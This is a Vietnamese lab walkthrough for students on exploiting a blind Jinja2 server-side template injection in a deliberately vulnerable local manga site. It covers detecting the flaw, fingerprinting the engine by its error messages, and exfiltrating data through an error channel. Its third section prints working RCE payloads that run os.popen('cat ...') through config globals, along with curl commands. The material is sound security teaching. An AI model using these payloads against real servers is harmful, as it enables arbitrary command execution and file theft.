# CP1 — Trinh sát, Fingerprint & Exfil (site MangaVerse)

## Sinh viên học được gì

- **Triage nhanh bằng DevTools (Network)**: gõ payload vào ô search, thấy `{{ 7/'7' }}` → **500** ⇒ input đang bị **thực thi** như template. Bước xác nhận zero-setup trước khi mở Burp.
- **Đào sâu bằng Burp Repeater**: lặp payload SSTI, encode, và đọc **raw response** — đúng quy trình pentest thật, thay vì một "nút bấm" dựng sẵn.
- Vì sao đây là **Blind SSTI**: render thành công bị server nuốt (không echo); chỉ khi **ép lỗi** thì dữ liệu mới lọt ra qua `str(e)` trong body 500.

Kết thúc CP1 bạn phải trả lời được: *"nhìn vào đâu (DevTools/Burp) để biết ô search chạy template engine, và vì sao phải làm nó LỖI mới đọc được flag?"*

---

## 1. Xác nhận lỗ hổng — điều kiện nào khiến site rò

| Điều kiện | Ở đâu | Vì sao cần |
| --- | --- | --- |
| Input được render như template | `victim/app.py` `/render`: `render_template_string(content)` | Chuỗi từ ô search bị **thực thi** như Jinja2, không phải dữ liệu |
| Lỗi bị ném ra response | `victim/app.py`: `except … return f'<pre>Error: {str(e)}</pre>', 500` | `str(e)` biến exception (kèm dữ liệu) thành **kênh truyền tin** |
| Site không tự lộ | FE chỉ hiện lưới truyện; request `/render` chạy ngầm | Buộc bạn **soi Burp** để thấy sink |

**Vì sao "blind":** `{{ 7*'7' }}` = `'7777777'` (hợp lệ) → server trả **200** và **vứt** kết quả → không thấy gì. Chỉ `{{ 7/'0' }}` (lỗi) mới nhét thông tin vào 500. Kênh khai thác = **lỗi**.

Chuẩn bị:

```bash
cd lab/lab01-successful-errors
./script.sh up            # victim → http://localhost:5000/
```

---

## 2. Triage nhanh bằng DevTools (Network) — "có bị thực thi không?"

Chưa cần Burp. Mở **DevTools → tab Network** (F12), rồi gõ payload vào ô **search**:

- Gõ `hello` → request `GET /render?content=hello` trả **200** (không lỗi).
- Gõ `{{ 7/'7' }}` → request `GET /render?content=…` trả **500**; mở tab **Response/Preview** thấy `unsupported operand type(s) for /: 'int' and 'str'`.

Cùng một ô mà biểu thức template gây **lỗi** còn chữ thường thì không → **input đang bị đánh giá như template** (code được thực thi). Trong lab BLIND này, **lỗi 500 mới là bằng chứng mạnh** — 200 chỉ nghĩa "không lỗi" (server nuốt output nên không phân biệt được "đã tính" với "chuỗi thường"). Xác nhận xong → chuyển sang Burp khai thác sâu.

> DevTools cũng đọc được body leak ở tab **Response**; nhưng để lặp payload / encode / bypass có hệ thống thì **Repeater** thoải mái hơn nhiều.

---

## 3. Đào sâu bằng Burp — fingerprint → exfil

> **Setup Burp.** Trỏ proxy trình duyệt vào Burp (mặc định `127.0.0.1:8080`), hoặc dùng
> **Burp embedded browser**. Target là **HTTP localhost** → **KHÔNG cần cài CA cert**.
> Tắt Intercept, để **Proxy → HTTP history** ghi lại traffic.

### 3.1 Bắt request & mở Repeater

1. **Bắt request trong Proxy history:** duyệt MangaVerse qua Burp; ô search phát ra chính endpoint bạn đã thấy ở Bước 2:
   ```http
   GET /render?content=berserk HTTP/1.1
   Host: localhost:5000
   ```
2. Chuột phải → **Send to Repeater** (Ctrl+R). Từ đây chỉ sửa tham số `content`, bấm **Send**, đọc **Response**.

### 3.2 Fingerprint template engine — bằng chữ ký LỖI (vì blind)

Fingerprint kinh điển dựa vào **nhìn output** (`{{7*7}}`→`49`; `{{7*'7'}}`→`7777777` = Jinja2 vs `49` = Twig). Ở đây **blind** — server nuốt output (mọi payload hợp lệ đều trả 200 "Update dữ liệu thành công"), nên phải đọc **thông báo lỗi**. Gửi lần lượt trong Repeater:

| `content=` | Response | Suy ra |
| --- | --- | --- |
| `{{7*7}}` , `{{7*'7'}}` | 200 (nuốt output) | KHÔNG fingerprint được bằng output → chuyển sang chữ ký lỗi |
| `${7*7}` , `<%= 7*7 %>` | 200, không lỗi | engine KHÔNG dùng `${}`/`<%=` → loại Freemarker/Thymeleaf (Java), ERB/EJS (Ruby/JS) |
| `{{` (thiếu đóng) | 500 `unexpected 'end of template'` | dùng delimiter `{{ }}` + phrasing Jinja2 |
| `{% bad %}` | 500 `Encountered unknown tag 'bad'.` | **chữ ký Jinja2** (Django: `Invalid block tag`; Twig: `Unknown "bad" tag`) |
| `{{7/'0'}}` | 500 `unsupported operand type(s) for /: 'int' and 'str'` | **TypeError native của Python** → backend Python → loại Twig (PHP) |
| `{{7/0}}` | 500 `division by zero` | `ZeroDivisionError` của Python |

**Kết luận:** delimiter `{{ }}`/`{% %}` gây lỗi (còn `${}`/`<%=` thì không) + thông báo lỗi **mang tên kiểu Python** ⇒ **Jinja2 (Python)**. Bài học blind: **ngôn ngữ của lỗi tố cáo backend** — không cần thấy output vẫn chốt được engine.

### 3.3 Exfil qua oracle `[].index(...)`

URL-encode payload (Burp: bôi đen → Ctrl+U):
- `{{ [].index(config.__class__.__init__.__globals__['os'].popen('cat /app/secret/flag_task2.txt').read()) }}` → 500, body chứa `FLAG{SSTI_BASIC…}`.
- Đổi lệnh sang `cat /flag_rce.txt` → 500, body chứa `FLAG{RCE_0wn3d…}` (RCE).

> **Fallback không cần Burp (`curl`):**
> ```bash
> curl -s "http://localhost:5000/render?content=%7B%7B7/%270%27%7D%7D"          # fingerprint 500
> curl -sG "http://localhost:5000/render" --data-urlencode \
>   "content={{ [].index(config.__class__.__init__.__globals__['os'].popen('cat /flag_rce.txt').read()) }}"
> ```

---

## 4. Kết quả — đọc raw response và nó chứng minh điều gì

Response trong Repeater/curl là **nguyên văn server trả** (không tô vẽ, không highlight — bạn tự soi flag):

```text
HTTP/1.1 500 INTERNAL SERVER ERROR
...
<pre>Error: 'FLAG{RCE_0wn3d_W3b_S3rv3r_v1a_SSTI}\n' is not in list</pre>
```

| Kiểm tra | PASS cần thấy | Chứng minh |
| --- | --- | --- |
| `{{ 7*'7' }}` | 200, không lỗi | render thành công bị nuốt → blind |
| `{{ 7/'0' }}` | 500 + `int' and 'str'` | backend Python/Jinja2 |
| SSTI/RCE exfil | 500 + `FLAG{SSTI_BASIC…}` / `FLAG{RCE_0wn3d…}` | đọc file tuỳ ý qua kênh lỗi |

**Kiểm chứng tự động** (không qua Burp):
```bash
./script.sh run          # → evidence/insecure/summary.json: engineLeaked/sstiLeak/rceLeak/errorLeaked = true
```

---

## Bài nộp và kết luận

Nộp ảnh **Burp Repeater** (request `/render?content=` + Response 500) cho thấy `FLAG{SSTI_BASIC…}` và `FLAG{RCE_0wn3d…}`, kèm một câu kết **giải thích tại sao**: ô search đưa input vào `render_template_string` nên chuỗi bị thực thi như Jinja2; render thành công bị nuốt (blind), nhưng `str(e)` biến mọi exception thành kênh rò, và `[].index(<data>)` ép `ValueError` nhét nội dung file vào chính thông báo lỗi.

## Câu hỏi thảo luận
- Vì sao "successful errors" hoạt động dù server không render kết quả cho attacker?
- Trong Burp history, tín hiệu nào (tên endpoint, tần suất 500) tố cáo một SSTI ẩn?
- `[].index(x)` khác gì các oracle khác (ZeroDivision, KeyError) về khả năng nhét dữ liệu?
